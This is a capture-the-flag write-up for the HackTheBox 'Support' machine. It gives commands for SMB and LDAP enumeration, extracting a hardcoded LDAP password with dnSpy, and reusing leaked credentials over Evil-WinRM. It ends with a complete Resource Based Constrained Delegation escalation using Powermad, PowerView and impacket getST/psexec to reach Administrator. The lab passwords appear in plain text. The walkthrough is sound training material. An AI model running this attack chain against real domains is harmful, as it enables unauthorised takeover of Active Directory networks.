---
title: "Support HackTheBox Writeup: DNSpy Analysis and LDAP Credentials"
description: >-
  Support HackTheBox Easy Windows machine writeup covering SMB Enumeration, EXE
  Binary Analysis, Debugging with DNSpy, Setting breakpoints and getting an LDAP
  password in clear text (DNSpy), with practi
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - support
  - smb-enumeration
  - exe-binary-analysis
  - debugging-with-dnspy
  - kerberos-user-enumeration-kerbrute
  - ldap-enumeration-ldapsearch
  - information-leakage
  - abusing-remote-management-users-group-evil-winrm
  - penetration-testing
  - privilege-escalation
---

# Support

{% embed url="https://app.hackthebox.com/machines/484" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* EXE Binary Analysis
* Debugging with DNSpy
* Setting breakpoints and getting an LDAP password in clear text (DNSpy)
* Kerberos User Enumeration (kerbrute)
* LDAP Enumeration (ldapsearch)
* Information Leakage
* Abusing Remote Management Users group (Evil-WinRM)
* SharpHound + BloodHound Enumeration
* Abusing Shared Support Accounts (GenericAll) (RBCD attack) (Resource Based Constrained Delegation)
* Resource Based Constrained Delegation Attack - Creating a Computer Object (powermad.ps1)
* Resource Based Constrained Delegation Attack - PowerView.ps1
* Resource Based Constrained Delegation Attack - Getting the impersonated service ticket (getST.py)
* Using the ticket to gain Administrator access (Privilege Escalation)
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="https://hacking-notes-jordan.gitbook.io/~gitbook/image?url=https:%2F%2F3892280740-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FOeqybfPyWliD6m1hbKa3%252Fuploads%252Fo2rnKrSfjXgEugmM3bpN%252Fimage.png%3Falt=media%26token=f926bbcb-20af-41c6-9325-7b565641549e&#x26;width=768&#x26;dpr=4&#x26;quality=100&#x26;sign=13a95f453743ff7d80a8a636b310fcf177817f872fc7fa53119ce971d2271c20" alt=""><figcaption></figcaption></figure>

#### **VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2136).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.174 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2137).png" alt=""><figcaption></figcaption></figure>

**Scan version of ports with Nmap:** Using Nmap to scan version of ports and extract information in "targeted" file:

```bash
nmap -sCV -p88,135,139,389,445,464,593,636,3268,3269,5985,9389,49664,49667,49679,49757,53952 10.10.11.174 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2138).png" alt=""><figcaption></figcaption></figure>

## **DC enumeration:** <a href="#enumeration-et-exploitation" id="enumeration-et-exploitation"></a>

### List smb:

Using CrackMapExec for SMB enumeration.

```bash
crackmapexec smb 10.10.11.174
```

<figure><img src="../../../.gitbook/assets/image (1549).png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file

<figure><img src="../../../.gitbook/assets/image (1551).png" alt=""><figcaption></figcaption></figure>

### **Kerberos List:**

Using Kerbrute to enumerate users.

```bash
kerbrute userenum -d support.htb --dc 10.10.11.174 /usr/share/SecLists/Usernames/xato-net-10-million-usernames.txt
```

<figure><img src="../../../.gitbook/assets/image (2139).png" alt=""><figcaption></figcaption></figure>

### **Exploration of network sharing:**

Search for shared folders in the network.

```bash
smbmap -H 10.10.11.174 -u none
```

<figure><img src="../../../.gitbook/assets/image (1552).png" alt=""><figcaption></figcaption></figure>

```bash
smbclient //10.10.11.174/support-tools -N
```

<figure><img src="../../../.gitbook/assets/image (1553).png" alt=""><figcaption></figcaption></figure>

We discover an interesting zip file called "UserInfo-exe-zip". To proceed, we use the `get` command to download it to our machine.

<figure><img src="../../../.gitbook/assets/image (1554).png" alt=""><figcaption></figcaption></figure>

### /_/_ Windows binary file analysis:/_/_

We will launch a Windows executable on a machine equipped with Windows.

To do this, we need to:

1. Transfer ZIP archive

<figure><img src="../../../.gitbook/assets/image (1532).png" alt=""><figcaption></figcaption></figure>

2. Migration of VPN Configuration
3. `/etc/hosts` Configuration

<figure><img src="../../../.gitbook/assets/image (1533).png" alt=""><figcaption></figcaption></figure>

To run the binary and identify all valid users, just enter the following command

```bash
./UserInfo.exe find -first * -last *
```

#### This binary will allow us to list users.

<figure><img src="../../../.gitbook/assets/image (1534).png" alt=""><figcaption></figcaption></figure>

#### Analysis of Windows binary file downloaded with DNspy.

{% embed url="https://github.com/dnSpy/dnSpy" %}

<figure><img src="../../../.gitbook/assets/image (1535).png" alt=""><figcaption></figcaption></figure>

### **Extraction of a clear password:**

Using DNspy to extract a clear password from a Windows binary.

<figure><img src="../../../.gitbook/assets/image (1537).png" alt=""><figcaption></figcaption></figure>

We will run the program, but we will pause only in the section where the text is clear.

<figure><img src="../../../.gitbook/assets/image (1538).png" alt=""><figcaption></figcaption></figure>

Here is the LDAP password:

<figure><img src="../../../.gitbook/assets/image (1539).png" alt=""><figcaption></figcaption></figure>

### **LDAP password verification:**

Checking the password extracted with CrackMapExec.

```bash
crackmapexec smb 10.10.11.174 -u 'ldap' -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz'
```

<figure><img src="../../../.gitbook/assets/image (1540).png" alt=""><figcaption></figcaption></figure>

### List of domain:

```bash
rpcclient -U 'ldap%nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' 10.10.11.174
```

#### Domain users

```
enumdomusers
```

<figure><img src="../../../.gitbook/assets/image (1541).png" alt=""><figcaption></figcaption></figure>

#### Domain groups

```bash
enumdomgroups
```

<figure><img src="../../../.gitbook/assets/image (1543).png" alt=""><figcaption></figcaption></figure>

#### User Descriptions:

```bash
querydispinfo
```

<figure><img src="../../../.gitbook/assets/image (1544).png" alt=""><figcaption></figcaption></figure>

#### Insert all valid domain users into a file.

```bash
rpcclient -U 'ldap%nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' 10.10.11.174 -c 'enumdomusers' | grep -oP '/[.*?/]' | grep -v 0x |tr -d '[]'
```

<figure><img src="../../../.gitbook/assets/image (1545).png" alt=""><figcaption></figcaption></figure>

#### We will now check whether the LDAP password is reused for one of the following users:

```bash
crackmapexec smb 10.10.11.174 -u users -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' --continue-on-success
```

However, this does not work.

<figure><img src="../../../.gitbook/assets/image (1546).png" alt=""><figcaption></figcaption></figure>

### **LDPA listing:**

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-ldap" %}

#### Using LDAP search to enumerate information.

```bash
ldapsearch -x -H ldap://10.10.11.174 -D 'support.htb/ldap' -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=<1_SUBDOMAIN>,DC=<TLD>"
```

#### A lot of data is available, however, by applying a filter on the song information, a password for the support user is discovered.

```bash
ldapsearch -x -H ldap://10.10.11.174 -D 'ldap@support.htb' -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=support,DC=htb" | grep -i "info:" -B 20
```

<figure><img src="../../../.gitbook/assets/image (1547).png" alt=""><figcaption></figcaption></figure>

## **Exploitation:**

#### Use CrackMapExec to confirm the password associated with the support account.

```bash
crackmapexec smb 10.10.11.174 -u 'support' -p 'Ironside47pleasure40Watchful'
```

This user is part of the remote management user group, allowing us to connect via Windows Remote Management (WinRM).

```bash
evil-winrm -i 10.10.11.174 -u 'support' -p 'Ironside47pleasure40Watchful'
```

### **Use of Evil-WinRM:**

Connect to the target system via Evil-WinRM using the identified information obtained.

<figure><img src="../../../.gitbook/assets/image (1548).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### **Review of current privileges:**<br>

Using the `whoami /priv` command to check user privileges, without success.<br>

<figure><img src="../../../.gitbook/assets/image (2140).png" alt=""><figcaption></figcaption></figure>

### **Analysis of membership groups:**

Using the `net user support` command to inspect the groups to which the user belongs.

Discovery of an apparently rare group, "shared support accounts".

<figure><img src="../../../.gitbook/assets/image (2141).png" alt=""><figcaption></figcaption></figure>

### **Use of BloodHound for Privilege Analysis:**

#### Using BloodHound tool to map access relationships.

{% embed url="https://github.com/BloodHoundAD/SharpHound" %}

<figure><img src="../../../.gitbook/assets/image (2142).png" alt=""><figcaption></figcaption></figure>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2143).png" alt=""><figcaption></figcaption></figure></div>

### **SharpHound execution for further analysis:**

Using SharpHound, a tool complementary to BloodHound, to collect additional data on access relationships.

```powershell
./SharpHound.exe -c All
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2144).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (2145).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Resource Based Constrained Delegation Attack:

{% embed url="https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/resource-based-constrained-delegation" %}

### **Vulnerability identification Resource Based Constrained Delegation Attack:**

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2146).png" alt=""><figcaption></figcaption></figure></div>

#### Deployment of the Powermad script to create a machine account.

{% embed url="https://github.com/Kevin-Robertson/Powermad/blob/master/Powermad.ps1" %}

```powershell
upload Powemad.ps1
Import-Module ./Powermad.ps1
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

#### Using PowerView to check machine account creation.

{% embed url="https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1" %}

```powershell
upload PowerView.ps1
Import-Module ./PowerView.ps1
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2147).png" alt=""><figcaption></figcaption></figure></div>

#### Definition of authorizations for the machine account using PowerShell commands.

```powershell
$ComputerSid = Get-DomainComputer SERVICEA -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer dc | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
```

#### With this command, we check whether the entire 'Get-DomainComputer dc' procedure works using the 'msds-allowedtoactonbehalfofather identity' properties.'

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2148).png" alt=""><figcaption></figcaption></figure></div>

### **Exploitation of vulnerability**

#### Using the Impacket tool to execute the `getST` command to get a TGT ticket that impersons the Administrator user.

```bash
impacket-getST -spn cifs/dc.support.htb -impersonate Administrator -dc-ip 10.10.11.174 support.htb/SERVICEA$:123456
```

<figure><img src="../../../.gitbook/assets/image (2149).png" alt=""><figcaption></figcaption></figure>

#### Configure the Administrator Kerberos environment by exporting `KRB5CCNAME`, then connect to the target system using Impacket `psexec`.<br>

```bash
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k dc.support.htb
```

<figure><img src="../../../.gitbook/assets/image (2150).png" alt=""><figcaption></figcaption></figure>

### Final Flag :)

<figure><img src="../../../.gitbook/assets/image (2151).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1414).png" alt="" width="563"><figcaption></figcaption></figure>
